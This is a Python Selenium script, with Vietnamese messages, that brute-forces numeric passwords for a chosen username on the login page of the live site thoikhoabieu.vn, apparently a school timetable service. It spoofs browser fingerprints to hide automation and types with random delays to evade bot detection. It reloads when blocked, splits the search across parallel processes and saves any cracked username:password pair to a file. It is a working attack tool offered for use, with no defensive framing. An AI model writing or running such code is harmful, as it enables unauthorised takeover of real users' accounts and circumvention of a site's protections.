from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.chrome.service import Service
from webdriver_manager.chrome import ChromeDriverManager
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
import time
import random
import os
import multiprocessing
from multiprocessing import Value, Lock

def clear():
    os.system('cls' if os.name == 'nt' else 'clear')

def setup_driver():
    options = Options()
    options.add_argument("--headless")  
    options.add_argument("--no-sandbox")
    options.add_argument("--disable-dev-shm-usage")
    options.add_argument("--disable-blink-features=AutomationControlled")
    options.add_experimental_option("excludeSwitches", ["enable-automation"])
    options.add_experimental_option('useAutomationExtension', False)

    service = Service(ChromeDriverManager().install())
    driver = webdriver.Chrome(service=service, options=options)
    
   
    driver.execute_cdp_cmd("Page.addScriptToEvaluateOnNewDocument", {
        "source": """
            Object.defineProperty(navigator, 'webdriver', {get: () => false});
            window.navigator.chrome = {runtime: {},};
            Object.defineProperty(navigator, 'languages', {get: () => ['vi-VN', 'vi', 'en']});
            Object.defineProperty(navigator, 'plugins', {get: () => [1, 2, 3, 4, 5]});
        """
    })
    return driver


def brute_force(start, end, username, length, found, lock):
    driver = setup_driver()
    driver.get("https://thoikhoabieu.vn/")
    time.sleep(8)

    for i in range(start, end):
        if found.value:
            break
        password = f"{i:0{length}d}"
        with lock:
            print(f"\r[{i+1:,}] Đang thử → {password}     ", end="", flush=True)

        try:
            user_box = driver.find_element(By.ID, "txtUserName")
            user_box.clear()
            user_box.send_keys(username)
            time.sleep(0.8)

            pass_box = driver.find_element(By.ID, "txtPassword")
            pass_box.clear()
            for char in password:
                pass_box.send_keys(char)
                time.sleep(random.uniform(0.1, 0.25))

            time.sleep(random.uniform(0.5, 1.0))  # Reduce wait time

            driver.find_element(By.ID, "btnLogin").click()
            
            try:
                WebDriverWait(driver, 5).until(
                    lambda d: any(x in d.current_url for x in ["/Home/Dashboard", "/Student", "thoi-khoa-bieu"]) or
                              ("sai tên đăng nhập hoặc mật khẩu" in d.page_source.lower() or "không đúng" in d.page_source.lower())
                )
            except:
                # Timeout, assume blocked or error
                with lock:
                    print(f"\n[😒] Có thể bị chặn tạm... reload trang...")
                driver.get("https://thoikhoabieu.vn/")
                time.sleep(10)
                continue

            if any(x in driver.current_url for x in ["/Home/Dashboard", "/Student", "thoi-khoa-bieu"]):
                with lock:
                    print(f"\n\n\033[92m[😁] RA PASS RỒI NGON THÍ!!! → {username}:{password}\033[0m")
                    with open("VIETSCHOOL_CRACKED.txt", "a", encoding="utf-8") as f:
                        f.write(f"{username}:{password}\n")
                    found.value = True
                break

            

        except Exception as e:
            with lock:
                print(f"\n[!!!] Lỗi: {e} → reload...")
            driver.get("https://thoikhoabieu.vn/")
            time.sleep(10)

    driver.quit()


clear()
print("="*65)
print("    VIETSCHOOL đoán mò  ")
print("    -_-  :0       ")
print("="*65)

username = input("\n[+] Nhập Tên đăng nhập (ví dụ: ai biết đang mò mà tự đoán ik): ").strip()
if not username:
    print("[-] Chưa nhập tài khoản!")
    exit()

while True:
    try:
        length = int(input("[+] Nhập số ký tự mật khẩu (thường là nhiêu ai biết đâu đoán nữa ik): "))
        if 4 <= length <= 8:
            break
        else:
            print("[-_-] Chỉ hỗ trợ 4-8 ký tự thôi ông ơi !")
    except:
        print("[-_-] Nhập số đi ơ cái thằng này, ơ sai rồi nhập lại đi!")

print(f"\n[😁] Bắt đầu mò {username} - mật khẩu {length} số")
print("[😊] Đang mở Chrome instances... (lần đầu hơi lâu xíu, đợi tí nhen cu)")

num_processes = min(multiprocessing.cpu_count(), 4)  # Limit to 4 to avoid overloading
total = 10**length
chunk_size = total // num_processes
processes = []
found = Value('b', False)
lock = Lock()

for i in range(num_processes):
    start = i * chunk_size
    end = (i + 1) * chunk_size if i < num_processes - 1 else total
    p = multiprocessing.Process(target=brute_force, args=(start, end, username, length, found, lock))
    processes.append(p)
    p.start()

for p in processes:
    p.join()

if not found.value:
    print(f"\n[-] Dò hết {total:,} mật khẩu mà không tìm thấy!")
    print("[-] Có thể mật khẩu không phải số thuần,do ngu đó hoặc tài khoản sai.")

print("\n[+] Hoàn tất!")
